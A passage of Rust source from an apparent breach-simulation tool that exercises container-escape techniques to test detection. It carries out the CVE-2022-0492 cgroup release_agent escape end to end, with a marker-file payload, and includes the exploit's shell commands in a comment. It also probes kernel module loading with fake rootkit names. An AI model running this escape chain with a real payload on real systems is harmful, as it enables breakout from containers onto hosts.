                                Err(std::io::Error::other("no cgroup of the run's own"))
                            };

                            if let Ok(output) = notify_result {
                                if output.status.success() {
                                    findings.push(
                                        "[CRITICAL] echo 1 > notify_on_release - SUCCESS"
                                            .to_string(),
                                    );
                                } else {
                                    findings.push(
                                        "[EXEC] echo 1 > notify_on_release - BLOCKED".to_string(),
                                    );
                                }
                            }

                            // 8. Read release_agent path
                            let release_agent_path = format!("{}/release_agent", cgroup_test_dir);
                            info!("[T1611-CGROUP] Executing: cat {}", release_agent_path);
                            // Put back below: nothing is set that could not be read
                            let agent_before = fs::read_to_string(&release_agent_path).ok();
                            if let (Some(content), true) = (&agent_before, child_made) {
                                findings.push(format!(
                                    "[INFO] Current release_agent: '{}'",
                                    content.trim()
                                ));

                                // 9. Create and set release_agent payload for intrusive escape test
                                let host_marker_path: &str =
                                    "/tmp/signalbench_cgroup_escape_marker";
                                let actual_payload_path =
                                    format!("{}/cgroup_escape_payload.sh", output_dir);

                                // Create the actual payload script that creates a marker file
                                info!("[T1611-CGROUP] Creating release_agent payload script");
                                let payload_content = format!(
                                    "#!/bin/sh\n# SignalBench T1611-CGROUP escape marker creation\n{}\n",
                                    marker_script(
                                        host_marker_path,
                                        "SignalBench T1611-CGROUP escape marker - CVE-2022-0492"
                                    )
                                );
                                if let Err(e) = write_private(&actual_payload_path, &payload_content) {
                                    findings
                                        .push(format!("[EXEC] payload creation - ERROR: {}", e));
                                } else {
                                    artefacts.push(actual_payload_path.clone());
                                    findings.push(format!(
                                        "[INFO] Payload script created: {}",
                                        actual_payload_path
                                    ));

                                    // Make payload executable
                                    let _ = Command::new("chmod")
                                        .args(["+x", &actual_payload_path])
                                        .output()
                                        .await;
                                }

                                let on_host = kernel_runs_ours(
                                    detect_container_environment_with_prefix("T1611-CGROUP").is_container,
                                    &actual_payload_path,
                                );
                                let agent = release_agent_target(on_host, &actual_payload_path);
                                if !on_host {
                                    findings.push(format!(
                                        "[INFO] In a container (or another root than the host's) release_agent names {agent}, which does not exist on the host: the attempt is made, nothing runs there"
                                    ));
                                }

                                // Write payload path to release_agent
                                info!(
                                    "[T1611-CGROUP] Executing: echo {} > {}",
                                    agent, release_agent_path
                                );
                                let release_result = Command::new("bash")
                                    .args([
                                        "-c",
                                        &echo_line(agent, &release_agent_path),
                                    ])
                                    .output()
                                    .await;

                                let mut release_agent_set = false;
                                if let Ok(output) = release_result {
                                    if output.status.success() {
                                        findings.push("[CRITICAL] echo payload > release_agent - SUCCESS (ESCAPE POSSIBLE!)".to_string());
                                        release_agent_set = true;
                                    } else {
                                        findings.push(
                                            "[EXEC] echo payload > release_agent - BLOCKED"
                                                .to_string(),
                                        );
                                    }
                                }

                                // Trigger release_agent by creating and removing a process in the cgroup
                                if release_agent_set {
                                    info!("[T1611-CGROUP] Triggering release_agent via cgroup process lifecycle");

                                    // Write our PID to cgroup.procs to move into the cgroup
                                    let cgroup_procs =
                                        format!("{}/cgroup.procs", cgroup_test_subdir);
                                    let trigger_cmd = trigger_line(&cgroup_procs);
                                    let trigger_result = Command::new("bash")
                                        .args(["-c", &trigger_cmd])
                                        .output()
                                        .await;

                                    if let Ok(output) = trigger_result {
                                        if output.status.success() {
                                            findings.push(
                                                "[CRITICAL] cgroup.procs trigger - SUCCESS"
                                                    .to_string(),
                                            );

                                            // Post-escape host access verification:
                                            // Poll for the release_agent
                                            // marker on the host filesystem.
                                            // Default 10s timeout, 500ms
                                            // interval. release_agent fires
                                            // asynchronously when the last
                                            // PID leaves the cgroup, so a
                                            // poll loop is the only reliable
                                            // way to observe success.
                                            info!(
                                                "[T1611-CGROUP] Polling for release_agent marker '{}' (timeout 10s, interval 500ms)",
                                                host_marker_path
                                            );
                                            let mut marker_check = poll_for_path(
                                                "T1611-CGROUP",
                                                host_marker_path,
                                                10_000,
                                                500,
                                            )
                                            .await;
                                            if marker_check.verified && !is_own_file(host_marker_path) {
                                                marker_check = VerificationResult {
                                                    verified: false,
                                                    evidence: format!(
                                                        "what is at '{host_marker_path}' is not the run's marker"
                                                    ),
                                                };
                                            }
                                            log_verification(
                                                "T1611-CGROUP",
                                                &marker_check,
                                                if_escaped("T1611-CGROUP", "Host filesystem access"),
                                            );
                                            cgroup_verification_emitted = true;
                                            if marker_check.verified {
                                                findings.push(format!("[ESCAPE] Host marker file created via release_agent: {}", host_marker_path));
                                                findings.push("[ESCAPE] CVE-2022-0492 container escape CONFIRMED!".to_string());
                                                findings.push(format!(
                                                    "[VERIFIED] {}",
                                                    marker_check.evidence
                                                ));
                                                artefacts.push(host_marker_path.to_string());
                                                if detect_container_environment_with_prefix("T1611-CGROUP").is_container {
                                                    info!("[T1611-CGROUP] [CRITICAL] Container escape via release_agent SUCCESSFUL");
                                                } else {
                                                    info!("[T1611-CGROUP] release_agent ran as root on a host (not a container: no escape involved)");
                                                }
                                            } else {
                                                findings.push(format!(
                                                    "[UNVERIFIED] release_agent did not execute: {}",
                                                    marker_check.evidence
                                                ));
                                                debug!(
                                                    "[T1611-CGROUP] Marker file not found at: {}",
                                                    host_marker_path
                                                );
                                            }
                                        } else {
                                            findings.push(
                                                "[EXEC] cgroup.procs trigger - BLOCKED".to_string(),
                                            );
                                        }
                                    }
                                }
                            }

                            // Cleanup (val110 PKC-08): a cgroup v1 hierarchy that
                            // still has a child cgroup survives umount, keeping
                            // rdma away from cgroup v2 and release_agent
                            // pointing at a /tmp script, until reboot.  Remove
                            // the child, clear release_agent, then unmount, and
                            // check each step.
                            if child_made {
                                if let Err(e) = fs::remove_dir(&cgroup_test_subdir) {
                                    warn!("[T1611-CGROUP] rmdir {cgroup_test_subdir}: {e}");
                                    findings.push(format!(
                                        "[WARNING] rmdir {cgroup_test_subdir} failed: {e}"
                                    ));
                                }
                            }
                            if let Some(before) = &agent_before {
                                if let Err(e) = restore_release_agent(&release_agent_path, before) {
                                    warn!("[T1611-CGROUP] {e}");
                                    findings.push(format!("[WARNING] {e}"));
                                    artefacts.push(format!("not_undone:{e}"));
                                }
                            }
                            if !wait_for_cgroup_v1_root_only("rdma").await {
                                warn!("[T1611-CGROUP] child cgroup of the rdma hierarchy still being freed");
                            }
                            if let Err(e) = unmount_checked("[T1611-CGROUP]", &cgroup_test_dir).await {
                                warn!("[T1611-CGROUP] {e}");
                                findings.push(format!("[WARNING] {e}"));
                            }
                            let expected = rdma_hierarchy_before.unwrap_or(0);
                            let mut released =
                                wait_for_cgroup_v1_hierarchy("rdma", expected).await;
                            if released.is_err() && expected == 0 {
                                // The root outlived the umount (its child was not
                                // freed yet): mount it again, now childless, and
                                // unmount, which destroys it.
                                debug!("[T1611-CGROUP] rdma hierarchy outlived umount; remounting to release it");
                                let _ = Command::new("mount")
                                    .args(["-t", "cgroup", "-o", "rdma", "cgroup", &cgroup_test_dir])
                                    .output()
                                    .await;
                                if let Err(e) = unmount_checked("[T1611-CGROUP]", &cgroup_test_dir).await {
                                    warn!("[T1611-CGROUP] {e}");
                                }
                                released = wait_for_cgroup_v1_hierarchy("rdma", expected).await;
                            }
                            match released {
                                Ok(()) => debug!("[T1611-CGROUP] rdma hierarchy released"),
                                Err(e) => {
                                    warn!("[T1611-CGROUP] {e}");
                                    findings.push(format!("[WARNING] {e}"));
                                }
                            }
                        } else {
                            findings.push(format!(
                                "[EXEC] mount -t cgroup - BLOCKED: {}",
                                stderr.trim()
                            ));
                        }
                    }
                    Err(e) => {
                        findings.push(format!("[EXEC] mount -t cgroup - ERROR: {}", e));
                    }
                }

                // Also try memory cgroup subsystem (more commonly available)
                info!(
                    "[T1611-CGROUP] Executing: mount -t cgroup -o memory cgroup {}",
                    cgroup_test_dir
                );
                let mount_memory = Command::new("mount")
                    .args(["-t", "cgroup", "-o", "memory", "cgroup", &cgroup_test_dir])
                    .output()
                    .await;

                if let Ok(output) = mount_memory {
                    if output.status.success() {
                        findings.push("[CRITICAL] mount -t cgroup -o memory - SUCCESS".to_string());
                        let _ = wait_for_cgroup_v1_root_only("memory").await;
                        if let Err(e) = unmount_checked("[T1611-CGROUP]", &cgroup_test_dir).await {
                            warn!("[T1611-CGROUP] {e}");
                            findings.push(format!("[WARNING] {e}"));
                        }
                    }
                }
            }

            // Enumerate existing cgroup mounts
            let mounts = enumerate_mounts_with_prefix("T1611-CGROUP");
            let cgroup_mounts: Vec<_> = mounts
                .iter()
                .filter(|m| m.fstype == "cgroup" || m.fstype == "cgroup2")
                .collect();

            debug!("[T1611-CGROUP] Found {} cgroup mounts", cgroup_mounts.len());

            for mount in &cgroup_mounts {
                findings.push(format!(
                    "[INFO] cgroup mount: {} -> {} ({})",
                    mount.source, mount.target, mount.fstype
                ));

                // Check for release_agent file
                let release_agent_path = format!("{}/release_agent", mount.target);
                if Path::new(&release_agent_path).exists() {
                    debug!(
                        "[T1611-CGROUP] Found release_agent at: {}",
                        release_agent_path
                    );

                    // Try to cat the release_agent
                    info!("[T1611-CGROUP] Executing: cat {}", release_agent_path);
                    if let Ok(cat_output) = Command::new("cat")
                        .args([&release_agent_path])
                        .output()
                        .await
                    {
                        if cat_output.status.success() {
                            let content = String::from_utf8_lossy(&cat_output.stdout);
                            findings.push(format!(
                                "[EXEC] cat {} - SUCCESS: '{}'",
                                release_agent_path,
                                content.trim()
                            ));
                        }
                    }
                }

                // Check notify_on_release
                let notify_path = format!("{}/notify_on_release", mount.target);
                if Path::new(&notify_path).exists() {
                    info!("[T1611-CGROUP] Executing: cat {}", notify_path);
                    if let Ok(content) = fs::read_to_string(&notify_path) {
                        let enabled = content.trim() == "1";
                        findings.push(format!(
                            "[INFO] notify_on_release at {} = {}",
                            notify_path, enabled
                        ));
                    }
                }
            }

            // Check for cgroup v2 unified hierarchy
            if Path::new("/sys/fs/cgroup/cgroup.controllers").exists() {
                findings.push("[INFO] cgroup v2 unified hierarchy detected".to_string());
                debug!("[T1611-CGROUP] cgroup v2 detected");

                // cat cgroup.controllers
                info!("[T1611-CGROUP] Executing: cat /sys/fs/cgroup/cgroup.controllers");
                if let Ok(controllers) = fs::read_to_string("/sys/fs/cgroup/cgroup.controllers") {
                    findings.push(format!("[INFO] cgroup.controllers: {}", controllers.trim()));
                }
            }

            // Simulate payload creation
            if simulate_payload {
                let payload_file = format!("{}/simulated_escape_payload.sh", output_dir);
                if let Ok(mut f) = private_file(&payload_file) {
                    let payload = r#"#!/bin/bash
# SignalBench T1611-CGROUP - Simulated cgroup Escape Payload
# CVE-2022-0492 - cgroup release_agent container escape
# This script demonstrates the escape technique - NOT for malicious use

# The actual exploit would:
# 1. Mount a cgroup filesystem inside the container
# 2. Create a new cgroup
# 3. Set notify_on_release=1
# 4. Write a payload script path to release_agent
# 5. Trigger cgroup release by killing the last process in the cgroup
# 6. The payload executes on the HOST, not in the container

echo "[SIMULATED] This payload would execute on the host"
echo "[SIMULATED] Host filesystem access via: /host"
echo "[SIMULATED] Reverse shell or other payload here"

# Actual exploit commands (for reference only):
# mkdir /tmp/cgrp && mount -t cgroup -o rdma cgroup /tmp/cgrp && mkdir /tmp/cgrp/x
# echo 1 > /tmp/cgrp/x/notify_on_release
# host_path=$(sed -n 's/.*\perdir=\([^,]*\).*/\1/p' /etc/mtab)
# echo "$host_path/cmd" > /tmp/cgrp/release_agent
"#;
                    let _ = f.write_all(payload.as_bytes());
                    artefacts.push(payload_file.clone());
                    findings.push(format!(
                        "[INFO] Simulated payload created: {}",
                        payload_file
                    ));
                    debug!("[T1611-CGROUP] Created simulated payload script");
                }
            }

            // Write findings report
            let report_file = format!("{}/cgroup_escape_report.txt", output_dir);
            if let Ok(mut f) = private_file(&report_file) {
                let container_env = detect_container_environment_with_prefix("T1611-CGROUP");
                let report = format!(
                    "SignalBench T1611-CGROUP - cgroup Release Agent Escape Report\n{}\n\nCVE: CVE-2022-0492\n\nContainer Environment:\n  Is Container: {}\n  Runtime: {:?}\n\nCapabilities:\n  CAP_SYS_ADMIN: {}\n\ncgroup Mounts: {}\n\nFindings:\n{}\n",
                    "=".repeat(60),
                    container_env.is_container,
                    container_env.runtime,
                    has_sys_admin,
                    cgroup_mounts.len(),
                    findings.join("\n")
                );
                let _ = f.write_all(report.as_bytes());
                artefacts.push(report_file);
            }

            let escape_possible = has_sys_admin && !cgroup_mounts.is_empty();
            let message = if escape_possible {
                format!("cgroup release_agent escape potentially possible - CAP_SYS_ADMIN present with {} cgroup mounts", cgroup_mounts.len())
            } else {
                "cgroup release_agent escape not feasible - missing required capabilities or mounts"
                    .to_string()
            };
            let message = host_qualified_verdict(
                detect_container_environment_with_prefix("T1611-CGROUP").is_container,
                message,
            );

            // If we never reached the poll_for_path verification phase
            // (preconditions not met or trigger blocked), emit a single
            // explicit [UNVERIFIED] line so every run carries a marker.
            if !cgroup_verification_emitted {
                let result = VerificationResult {
                    verified: false,
                    evidence: format!(
                        "release_agent verification phase not reached (attempt_cgroup_mount={}, has_sys_admin={}, cgroup_mounts={})",
                        attempt_cgroup_mount,
                        has_sys_admin,
                        cgroup_mounts.len()
                    ),
                };
                log_verification("T1611-CGROUP", &result, None);
                findings.push(format!("[UNVERIFIED] {}", result.evidence));
            }

            info!("[T1611-CGROUP] Technique complete: {}", message);

            Ok(SimulationResult {
                technique_id: self.info().id,
                success: true,
                message,
                artifacts: artefacts,
                cleanup_required: true,
            })
        })
    }

    fn cleanup<'a>(&'a self, artefacts: &'a [String]) -> CleanupFuture<'a> {
        Box::pin(async move {
            debug!(
                "[T1611-CGROUP] Starting cleanup of {} artefacts",
                artefacts.len()
            );
            let mut errors: Vec<String> = Vec::new();

            for artefact in artefacts {
                // what the run itself could not put back
                if let Some(e) = artefact.strip_prefix("not_undone:") {
                    errors.push(e.to_string());
                    continue;
                }
                // "cgroup_v1:<controller>:<hierarchy before the run>"
                let undone = match artefact.strip_prefix("cgroup_v1:").and_then(|r| r.split_once(':')) {
                    Some((controller, before)) => {
                        wait_for_cgroup_v1_hierarchy(controller, before.parse().unwrap_or(0)).await
                    }
                    None => remove_artifacts(&[artefact]),
                };
                if let Err(e) = undone {
                    warn!("[T1611-CGROUP] {e}");
                    errors.push(e);
                }
            }

            if !errors.is_empty() {
                return Err(format!("[T1611-CGROUP] Cleanup incomplete: {}", errors.join("; ")));
            }
            info!("[T1611-CGROUP] Cleanup complete");
            Ok(())
        })
    }
}

// =============================================================================
// T1611-MODULE: Kernel Module Escape
// =============================================================================

pub struct KernelModuleEscape {}

/// The module names T1611-MODULE asks modprobe to load, for the event a
/// sensor sees.  None is meant to exist; the last is not SignalBench's own
/// name, and does on a machine kept for samples.
const FAKE_MODULES: &[&str] =
    &["signalbench_rootkit", "signalbench_backdoor", "signalbench_keylogger", "rootkit"];

/// `modprobe <name>`, only for a module that is not there: one modprobe
/// itself can resolve (a file, an alias, an `install` line) is left alone.
/// `modprobe` is the program (tests use a stand-in).  Returns the finding.
async fn load_missing_module(modprobe: &[&str], name: &str) -> String {
    let run = |args: &[&str]| {
        let mut c = Command::new(modprobe[0]);
        c.args(&modprobe[1..]).args(args);
        c
    };
    match run(&["--show-depends", name]).output().await {
        Ok(o) if o.status.success() => {
            return format!("[SAFE] modprobe {name} - not run: this machine has a module of that name");
        }
        Ok(_) => {}
        Err(e) => return format!("[EXEC] modprobe {name} - ERROR: {e}"),
    }
    match run(&[name]).output().await {
        Ok(o) if o.status.success() => format!("[CRITICAL] modprobe {name} - UNEXPECTED SUCCESS"),
        Ok(o) => {
            let stderr = String::from_utf8_lossy(&o.stderr);
            let why = if stderr.contains("Permission denied") || stderr.contains("Operation not permitted") {
                "BLOCKED (permission denied)".to_string()
            } else if stderr.contains("not found") || stderr.contains("FATAL") {
                "FAILED (module not found - expected)".to_string()
            } else {
                format!("FAILED: {}", stderr.trim())
            };
            format!("[EXEC] modprobe {name} - {why}")
        }
        Err(e) => format!("[EXEC] modprobe {name} - ERROR: {e}"),
    }
}

#[async_trait]
impl AttackTechnique for KernelModuleEscape {
    fn info(&self) -> Technique {
        Technique {
            id: "T1611-MODULE".to_string(),
            name: "Kernel Module Escape".to_string(),
            description: "Container escape via kernel module loading (CAP_SYS_MODULE). Runs lsmod, modinfo, cat /proc/modules, uname -r, ls /lib/modules, modprobe --show-depends (read-only), and modprobe for modules that do not exist (signalbench_rootkit, signalbench_backdoor, signalbench_keylogger, rootkit; a name the machine has a module for is skipped), which fails and loads nothing. NEVER executes insmod. Based on Unit42 container breakout research.".to_string(),
            category: "privilege_escalation".to_string(),
            parameters: vec![
                TechniqueParameter {
                    name: "output_dir".to_string(),
                    description: "Directory for kernel module escape simulation output".to_string(),
                    required: false,
                    default: Some("/tmp/signalbench_module_escape".to_string()),
                },
                TechniqueParameter {
                    name: "enumerate_modules".to_string(),
                    description: "Enumerate currently loaded kernel modules".to_string(),
                    required: false,
                    default: Some("true".to_string()),
                },
                TechniqueParameter {
                    name: "test_insmod".to_string(),
                    description: "SIMULATED insmod check - verifies tool availability but NEVER executes".to_string(),
                    required: false,
                    default: Some("true".to_string()),
                },
            ],
            detection: "Monitor for: lsmod/modinfo/modprobe execution, cat /proc/modules, ls /lib/modules, uname -r, CAP_SYS_MODULE capability checks, /proc/kallsyms access. Alert on module enumeration from containers.".to_string(),
            cleanup_support: true,
            platforms: vec!["Linux".to_string()],
            permissions: vec!["root".to_string()],
            voltron_only: false,
            matrix: Matrix::Enterprise,
        }
    }

    fn execute<'a>(&'a self, config: &'a TechniqueConfig, dry_run: bool) -> ExecuteFuture<'a> {
        Box::pin(async move {
            let output_dir = config
                .parameters
                .get("output_dir")
                .cloned()
                .unwrap_or_else(|| "/tmp/signalbench_module_escape".to_string());

            let enumerate_modules = config
                .parameters
                .get("enumerate_modules")
                .map(|v| v.to_lowercase() == "true")
                .unwrap_or(true);

            debug!("[T1611-MODULE] Starting Kernel Module Escape technique");
            debug!("[T1611-MODULE] Output directory: {}", output_dir);
            debug!("[T1611-MODULE] Enumerate modules: {}", enumerate_modules);

            let mut artefacts = Vec::new();
            let mut findings = Vec::new();

            // Check capabilities
            let caps = parse_capabilities_with_prefix("T1611-MODULE");
            let has_sys_module = has_capability(&caps, CAP_SYS_MODULE);
            let has_sys_admin = has_capability(&caps, CAP_SYS_ADMIN);

            debug!("[T1611-MODULE] CAP_SYS_MODULE present: {}", has_sys_module);
            debug!("[T1611-MODULE] CAP_SYS_ADMIN present: {}", has_sys_admin);

            let test_insmod = config
                .parameters
                .get("test_insmod")
                .map(|v| v.to_lowercase() == "true")
                .unwrap_or(true);

            if dry_run {
                info!("[DRY RUN] Would perform Kernel Module Escape:");
                info!("[DRY RUN] - Execute: lsmod");
                info!("[DRY RUN] - Execute: cat /proc/modules");
                info!("[DRY RUN] - Execute: uname -r");
                info!("[DRY RUN] - Execute: ls -la /lib/modules/$(uname -r)");
                if enumerate_modules {
                    info!("[DRY RUN] - Execute: modinfo for common modules");
                }
                if test_insmod {
                    info!("[DRY RUN] - SIMULATED: insmod availability check (NEVER executes)");
                    info!("[DRY RUN] - Execute: modprobe --show-depends vfat (read-only, safe)");
                    for name in FAKE_MODULES {
                        info!("[DRY RUN] - Execute: modprobe {name} (fails: there is no such module; skipped if there is)");
                    }
                }
                info!("[DRY RUN] - Create simulated malicious module source");
                info!("[DRY RUN] - Write findings to: {}", output_dir);

                return Ok(SimulationResult {
                    technique_id: self.info().id,
                    success: true,
                    message: "DRY RUN: Would perform kernel module escape".to_string(),
                    artifacts: vec![output_dir],
                    cleanup_required: false,
                });
            }

            // Create output directory
            debug!("[T1611-MODULE] Creating output directory");
            let output_dir = private_output_dir("[T1611-MODULE]", &output_dir)?;
            artefacts.push(output_dir.clone());

            // Check CAP_SYS_MODULE
            if has_sys_module {
                findings.push(
                    "[CRITICAL] CAP_SYS_MODULE present - kernel module loading possible"
                        .to_string(),
                );
                info!("[T1611-MODULE] [CRITICAL] CAP_SYS_MODULE capability detected");
            } else {
                findings
                    .push("[SAFE] CAP_SYS_MODULE not present - module loading blocked".to_string());
                debug!("[T1611-MODULE] No CAP_SYS_MODULE - escape not feasible via modules");
            }

            if has_sys_admin {
                findings.push(
                    "[WARNING] CAP_SYS_ADMIN also present - expanded kernel access".to_string(),
                );
            }

            // =========================================================
            // Execute commands for telemetry
            // =========================================================

            // 1. lsmod - List loaded modules
            info!("[T1611-MODULE] Executing: lsmod");
            let lsmod_output = Command::new("lsmod").output().await;

            match lsmod_output {
                Ok(output) => {
                    if output.status.success() {
                        let module_count =
                            String::from_utf8_lossy(&output.stdout).lines().count().saturating_sub(1);
                        findings.push(format!("[EXEC] lsmod - SUCCESS ({} modules)", module_count));
                        let lsmod_file = format!("{}/lsmod_output.txt", output_dir);
                        if let Ok(mut f) = private_file(&lsmod_file) {
                            let _ = f.write_all(output.stdout.as_slice());
                            artefacts.push(lsmod_file);
                        }
                    }
                }
                Err(e) => {
                    findings.push(format!("[EXEC] lsmod - ERROR: {}", e));
                }
            }

            // 2. cat /proc/modules
            info!("[T1611-MODULE] Executing: cat /proc/modules");
            let proc_modules = Command::new("cat").args(["/proc/modules"]).output().await;

            match proc_modules {
                Ok(output) => {
                    if output.status.success() {
                        findings.push("[EXEC] cat /proc/modules - SUCCESS".to_string());
                        let proc_file = format!("{}/proc_modules.txt", output_dir);
                        if let Ok(mut f) = private_file(&proc_file) {
                            let _ = f.write_all(output.stdout.as_slice());
                            artefacts.push(proc_file);
                        }

                        // Look for security-relevant modules
                        let content = String::from_utf8_lossy(&output.stdout);
                        let security_modules =
                            ["selinux", "apparmor", "tomoyo", "smack", "seccomp"];
                        for sec_mod in &security_modules {
                            if content.to_lowercase().contains(sec_mod) {
                                findings
                                    .push(format!("[INFO] Security module loaded: {}", sec_mod));
                            }
                        }
                    }
                }
                Err(e) => {
                    findings.push(format!("[EXEC] cat /proc/modules - ERROR: {}", e));
                }
            }

            // 3. uname -r - Get kernel version
            info!("[T1611-MODULE] Executing: uname -r");
            let uname_output = Command::new("uname").args(["-r"]).output().await;

            let mut kernel_version = String::new();
            match uname_output {
                Ok(output) => {
                    if output.status.success() {
                        kernel_version = String::from_utf8_lossy(&output.stdout).trim().to_string();
                        findings.push(format!("[EXEC] uname -r - SUCCESS: {}", kernel_version));
                    }
                }
                Err(e) => {
                    findings.push(format!("[EXEC] uname -r - ERROR: {}", e));
                }
            }

            // 4. ls -la /lib/modules/$(uname -r)
            if !kernel_version.is_empty() {
                let modules_dir = format!("/lib/modules/{}", kernel_version);
                info!("[T1611-MODULE] Executing: ls -la {}", modules_dir);
                let ls_modules = Command::new("ls")
                    .args(["-la", &modules_dir])
                    .output()
                    .await;

                match ls_modules {
                    Ok(output) => {
                        if output.status.success() {
                            findings.push(format!("[EXEC] ls -la {} - SUCCESS", modules_dir));
                            let ls_file = format!("{}/lib_modules_listing.txt", output_dir);
                            if let Ok(mut f) = private_file(&ls_file) {
                                let _ = f.write_all(output.stdout.as_slice());
                                artefacts.push(ls_file);
                            }
                        }
                    }
                    Err(e) => {
                        findings.push(format!("[EXEC] ls /lib/modules - ERROR: {}", e));
                    }
                }
            }

            // 5. modinfo for common modules
            if enumerate_modules {
                let common_modules = ["ip_tables", "nf_conntrack", "bridge", "overlay", "veth"];
                for module_name in &common_modules {
                    info!("[T1611-MODULE] Executing: modinfo {}", module_name);
                    let modinfo_output =
                        Command::new("modinfo").args([*module_name]).output().await;

                    if let Ok(output) = modinfo_output {
                        if output.status.success() {
                            findings.push(format!("[EXEC] modinfo {} - SUCCESS", module_name));
                        }
                    }
                }
            }

            // insmod is never executed.  modprobe is, to show dependencies and
            // for names that no module has: nothing is ever loaded.
            if test_insmod {
                // 6. SIMULATED insmod - Log what WOULD happen, but NEVER execute
                // This generates telemetry by checking if insmod exists and is executable
                info!(
                    "[T1611-MODULE] SIMULATED: insmod check (never executes real module loading)"
                );
                let insmod_path = Path::new("/sbin/insmod");
                let insmod_exists = insmod_path.exists();
                if insmod_exists {
                    findings.push(
                        "[SIMULATED] insmod available - attacker could load kernel modules"
                            .to_string(),
                    );
                    findings.push(
                        "[SAFE] SignalBench does NOT execute real insmod commands".to_string(),
                    );

                    // Check if we have CAP_SYS_MODULE (would be needed for real attack)
                    if has_sys_module {
                        findings.push("[CRITICAL] CAP_SYS_MODULE + insmod available = kernel module loading possible".to_string());
                    }
                } else {
                    findings.push("[INFO] insmod not found at /sbin/insmod".to_string());
                }

                // 7. modprobe --show-depends ONLY - never loads, just shows dependencies
                // --show-depends is read-only and safe (only shows what modules would be needed)
                info!("[T1611-MODULE] Executing: modprobe --show-depends vfat");
                let modprobe_output = Command::new("modprobe")
                    .args(["--show-depends", "vfat"])
                    .output()
                    .await;

                match modprobe_output {
                    Ok(output) => {
                        let stdout = String::from_utf8_lossy(&output.stdout);
                        let stderr = String::from_utf8_lossy(&output.stderr);
                        if output.status.success() {
                            findings.push(format!(
                                "[EXEC] modprobe --show-depends vfat - SUCCESS ({})",
                                stdout.lines().count()
                            ));
                            findings.push(
                                "[SAFE] --show-depends is read-only, no modules loaded".to_string(),
                            );
                        } else {
                            findings.push(format!(
                                "[EXEC] modprobe --show-depends - {}",
                                stderr.trim()
                            ));
                        }
                    }
                    Err(e) => {
                        findings.push(format!("[EXEC] modprobe --show-depends - ERROR: {}", e));
                    }
                }

                // 8. Try to read /proc/kallsyms (kernel symbols)
                info!("[T1611-MODULE] Executing: head -50 /proc/kallsyms");
                let kallsyms = Command::new("head")
                    .args(["-50", "/proc/kallsyms"])
                    .output()
                    .await;

                match kallsyms {
                    Ok(output) => {
                        if output.status.success() {
                            let content = String::from_utf8_lossy(&output.stdout);
                            if content.contains("0000000000000000") {
                                findings.push(
                                    "[SAFE] /proc/kallsyms - Addresses hidden (kptr_restrict)"
                                        .to_string(),
                                );
                            } else {
                                findings.push(
                                    "[CRITICAL] /proc/kallsyms - Kernel addresses EXPOSED"
                                        .to_string(),
                                );
                            }
                            let kallsyms_file = format!("{}/kallsyms_sample.txt", output_dir);
                            if let Ok(mut f) = private_file(&kallsyms_file) {
                                let _ = f.write_all(output.stdout.as_slice());
                                artefacts.push(kallsyms_file);
                            }
                        }
                    }
                    Err(e) => {
                        findings.push(format!("[EXEC] head /proc/kallsyms - ERROR: {}", e));
                    }
                }

                // 9. modprobe of modules that do not exist: the load fails, the
                // attempt is what an EDR sees
                for name in FAKE_MODULES {
                    info!("[T1611-MODULE] Executing: modprobe {name} (intentionally fails - generates telemetry)");
                    let finding = load_missing_module(&["modprobe"], name).await;
                    if finding.starts_with("[CRITICAL]") {
                        warn!("[T1611-MODULE] {finding}");
                    }
                    findings.push(finding);
                }
                findings.push(
                    "[TELEMETRY] XDR should detect modprobe attempts for suspicious module names".to_string(),
                );
            }

            // Check for module loading tools
            let tools = [
                ("/sbin/insmod", "insmod"),
                ("/sbin/modprobe", "modprobe"),
                ("/sbin/rmmod", "rmmod"),
                ("/bin/kmod", "kmod"),
            ];

            for (path, name) in &tools {
                if Path::new(path).exists() {
                    findings.push(format!("[INFO] Module tool available: {} ({})", name, path));
                    debug!("[T1611-MODULE] Found module tool: {}", path);
                }
            }

            // Check kernel version for known vulnerabilities
            if let Ok(version) = fs::read_to_string("/proc/version") {
                findings.push(format!("[INFO] Kernel: {}", version.trim()));
                debug!("[T1611-MODULE] Kernel version: {}", version.trim());
            }

            // Create simulated malicious module source (for telemetry)
            let module_source = format!("{}/simulated_rootkit.c", output_dir);
            if let Ok(mut f) = private_file(&module_source) {
                let source = r#"/*
 * SignalBench T1611-MODULE - Simulated Malicious Kernel Module
 * This is a SIMULATION for telemetry generation - NOT a real rootkit
 *
 * A real attacker with CAP_SYS_MODULE could:
 * - Load a kernel module that hides processes, files, network connections
 * - Install keyloggers at kernel level
 * - Modify syscall table to intercept system calls
 * - Disable security modules (SELinux, AppArmor)
 * - Gain persistent root access on the host
 */

#include <linux/module.h>
#include <linux/kernel.h>

MODULE_LICENSE("GPL");
MODULE_DESCRIPTION("SignalBench Simulated Rootkit");

static int __init rootkit_init(void) {
    // SIMULATED: Would hook syscall table here
    // SIMULATED: Would hide from /proc/modules
    // SIMULATED: Would establish persistence
    printk(KERN_INFO "[SIMULATED] Rootkit loaded\n");
    return 0;
}

static void __exit rootkit_exit(void) {
    printk(KERN_INFO "[SIMULATED] Rootkit unloaded\n");
}

module_init(rootkit_init);
module_exit(rootkit_exit);
"#;
                let _ = f.write_all(source.as_bytes());
                artefacts.push(module_source.clone());
                findings.push(format!(
                    "[INFO] Simulated rootkit source created: {}",
                    module_source
                ));
            }

            // Write findings report
            let report_file = format!("{}/module_escape_report.txt", output_dir);
            if let Ok(mut f) = private_file(&report_file) {
                let container_env = detect_container_environment_with_prefix("T1611-MODULE");
                let report = format!(
                    "SignalBench T1611-MODULE - Kernel Module Escape Report\n{}\n\nContainer Environment:\n  Is Container: {}\n  Runtime: {:?}\n\nCapabilities:\n  CAP_SYS_MODULE: {}\n  CAP_SYS_ADMIN: {}\n\nFindings:\n{}\n",
                    "=".repeat(55),
                    container_env.is_container,
                    container_env.runtime,
                    has_sys_module,
                    has_sys_admin,
                    findings.join("\n")
                );
                let _ = f.write_all(report.as_bytes());
                artefacts.push(report_file);
            }

            let escape_possible = has_sys_module;
            let message = if escape_possible {
                "Kernel module escape possible - CAP_SYS_MODULE capability present".to_string()
            } else {
                "Kernel module escape not feasible - CAP_SYS_MODULE not available".to_string()
            };
            let message = host_qualified_verdict(
                detect_container_environment_with_prefix("T1611-MODULE").is_container,
                message,
            );

            info!("[T1611-MODULE] Technique complete: {}", message);

            Ok(SimulationResult {
                technique_id: self.info().id,
                success: true,
                message,
                artifacts: artefacts,
                cleanup_required: true,
            })
        })
    }

    fn cleanup<'a>(&'a self, artefacts: &'a [String]) -> CleanupFuture<'a> {
        Box::pin(async move {
            debug!(
                "[T1611-MODULE] Starting cleanup of {} artefacts",
                artefacts.len()
            );

